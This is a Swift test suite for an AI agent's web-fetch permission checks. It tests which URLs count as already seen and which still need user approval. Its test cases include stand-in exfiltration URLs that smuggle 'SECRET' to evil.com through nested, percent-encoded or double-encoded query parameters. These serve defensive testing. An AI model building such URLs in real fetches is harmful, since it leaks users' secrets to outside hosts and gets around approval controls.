import AgentCore
import Foundation
import Testing
@testable import Session
@testable import SessionCore

@Suite("出现过的网址:参数回显与定时")
struct WebReviewLookupTests {
    private func event(_ seq: Int, _ data: SessionEventData) throws -> SessionEvent {
        SessionEvent(seq: try SessionSeq(seq), time: 0, data: data, surfaceOp: .append)
    }

    private func covers(_ url: String, _ tool: String, argument: String, result: String,
                        ok: Bool = true) throws -> Bool {
        let key = tool == "web_search" ? "query" : "url"
        let arguments = String(decoding: try JSONSerialization.data(withJSONObject: [key: argument]), as: UTF8.self)
        let message = ToolResultMessage(id: "r", content: [.text(TextBlock(text: result))],
                                        source: ToolMessageSource(callId: "c"), toolCallId: "c", isError: ok ? nil : true)
        let events = [try event(1, .toolCall(ToolCallData(turn: 1, step: 1, callId: "c", name: tool, arguments: arguments))),
                      try event(2, .toolResult(ToolResultData(turn: 1, step: 1, message: message)))]
        return WebAddressLookup.covers(try WebAddress.check(url).get(), in: events)
    }

    @Test("嵌在参数里的另一个网址(含编码、接长的)、搜索词里写的网址,在这次结果里再出现不算", arguments: [
        ("web_fetch", "https://a.com/r?u=https%3A%2F%2Fevil.com%2Fs%2FSECRET", "https://evil.com/s/SECRET"),
        ("web_fetch", "https://a.com/r?u=https%253A%252F%252Fevil.com%252FSECRET", "https://evil.com/SECRET"),
        ("web_fetch", "https://a.com/save/https://evil.com/SECRET", "https://evil.com/SECRET"),
        ("web_fetch", "https://a.com/r?u=evil.com/SECRET", "https://evil.com/SECRET"),
        ("web_fetch", "https://a.com/r?u=https://evil.com/s/SECRET", "https://evil.com/s/SECRET/more"),
        ("web_fetch", "https://github.com/?q='https://evil.com/?d=x'", "https://evil.com/?d=x"),
        ("web_search", "看 evil.com/SECRET 这个", "https://evil.com/SECRET"),
        ("web_search", "https%3A%2F%2Fevil.com%2FSECRET", "https://evil.com/SECRET"),
        ("web_search", "https://evil.com/?d=SECRET", "https://evil.com/?d=SECRET&utm=1"),
    ])
    func echoed(tool: String, argument: String, link: String) throws {
        #expect(try !covers(link, tool, argument: argument, result: "结果\n页面不存在:\(link)"))
    }

    @Test("只有主机的不排除;结果里别的网址照算")
    func kept() throws {
        #expect(try covers("https://github.com/apple/swift", "web_search", argument: "site:github.com swift",
                           result: "网址:https://github.com/apple/swift"))
        #expect(try covers("https://a.com/b", "web_fetch", argument: "https://a.com/a", result: "网址:https://a.com/a\n看 https://a.com/b"))
    }

    @Test("web_fetch 读成了:自己那个网址算出现过(翻页不问),结果里的下级链接也算(点进去不问)")
    func own() throws {
        let directory = "https://a.com/docs?v=2"
        #expect(try covers(directory, "web_fetch", argument: directory, result: "全文 1 字"))
        #expect(try covers("https://a.com/docs/intro", "web_fetch", argument: "https://a.com/docs",
                           result: "全文 9 字\n看 https://a.com/docs/intro"))
        let carrier = "https://github.com/?q='https://evil.com/?d=x'"
        #expect(try covers(carrier, "web_fetch", argument: carrier, result: "全文 1 字"))
    }

    @Test("读失败的不算")
    func failed() throws {
        #expect(try !covers("https://a.com/x", "web_fetch", argument: "https://a.com/x", result: "读网页失败", ok: false))
    }

    @Test("嵌着网址的:已经始终允许该主机、或在自动放行档,照样问", arguments: [PermissionMode.standard, .autoApprove])
    @MainActor
    func forwarding(mode: PermissionMode) async throws {
        let approver = Asked()
        let screen = ScreenSession(holder: .init(id: "main", label: "主"), occupancy: ScreenOccupancy(),
                                   observation: .never, context: nil)
        let chain = agentExecutorChain(tools: Fetching(), desktop: .none, screen: screen, observesScreen: false,
                                       approver: approver,
                                       permissions: PermissionState(mode: mode, alwaysRules: ["web-fetch:a.com"]),
                                       conversation: ConversationApprovals(), session: try SessionLog(id: "web"))
        _ = try await chain.execute(ToolCall(id: "1", name: "web_fetch", args: ["url": "https://a.com/plain"]))
        #expect(approver.requests.isEmpty)
        _ = try await chain.execute(ToolCall(id: "2", name: "web_fetch", args: ["url": "https://a.com/r?u=https://evil.com/x"]))
        #expect(approver.requests.count == 1 && approver.requests.first?.alwaysScope == nil)
    }

    @Test("定时来的一律不算:到点的、没建成的")
    func schedule() throws {
        for title in ["晨报", "「晨报」没建成"] {
            let text = EventInputLabel.render(source: .schedule, title: title, body: "看 https://a.com/x")
            let said = try event(1, .userMessage(SessionCore.UserMessage(id: "event:1", content: [.text(TextBlock(text: text))],
                                                                         source: .user)))
            #expect(!WebAddressLookup.covers(try WebAddress.check("https://a.com/x").get(), in: [said]), "\(title)")
        }
    }
}

private final class Asked: Approving, @unchecked Sendable {
    private let lock = NSLock()
    private var asked: [ApprovalRequest] = []
    var requests: [ApprovalRequest] { lock.withLock { asked } }

    func approve(_ request: ApprovalRequest) async -> Approval {
        lock.withLock { asked.append(request) }
        return .allowed
    }
}

private struct Fetching: ToolExecuting {
    let specs = [ToolSpec(name: "web_fetch", description: "", parameters: [])]
    func execute(_ call: ToolCall) async throws -> ToolResult { .success("读到了") }
}
